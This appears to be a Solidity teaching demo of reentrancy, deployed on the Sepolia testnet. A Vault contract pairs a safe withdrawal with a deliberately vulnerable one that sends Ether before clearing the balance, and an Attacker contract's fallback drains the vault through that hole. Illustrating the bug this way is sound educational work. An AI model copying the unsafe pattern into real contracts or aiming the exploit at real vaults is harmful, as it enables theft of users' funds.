// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.19;
//https://sepolia.etherscan.io/address/0x6648f2C2dc49081138F5FB2A0c881D60d1Bd221C#code
//https://sepolia.etherscan.io/address/0x5a0D0eF21aFf5854Cd5e16C4dC17bCE70F0cd6cA#code
interface IVault {
    function deposit() external payable;
    function withdrawSafe(address payable holder) external;
    function withdrawUnsafe(address payable holder) external;
}

contract Vault is IVault {
    mapping(address => uint256) public balance;

    function deposit() external payable {
        balance[msg.sender] += msg.value;
    }

    function withdrawSafe(address payable holder) external {
        require(msg.sender == holder);
        uint256 amount = balance[holder];
        require(amount > 0);
        balance[holder] = 0;
        (bool ok, ) = holder.call{value: amount}("");
        require(ok);
    }

    function withdrawUnsafe(address payable holder) external {
        require(msg.sender == holder);
        uint256 amount = balance[holder];
        require(amount > 0);
        (bool ok, ) = holder.call{value: amount}("");
        require(ok);
        balance[holder] = 0;
    }
}

interface IAttacker {
    function depositToVault(address vault) external payable;
    function attack(address vault) external;
}

contract Attacker is IAttacker {
    IVault public vault;
    uint256 public amount;
    bool internal attacking;

    function depositToVault(address vault_) external payable {
        vault = IVault(vault_);
        amount = msg.value;
        vault.deposit{value: msg.value}();
    }

    fallback() external payable {
        if (attacking && address(vault).balance >= amount) {
            vault.withdrawUnsafe(payable(address(this)));
        }
    }

    function attack(address vault_) external {
        vault = IVault(vault_);
        attacking = true;
        vault.withdrawUnsafe(payable(address(this)));
        attacking = false;
    }
}

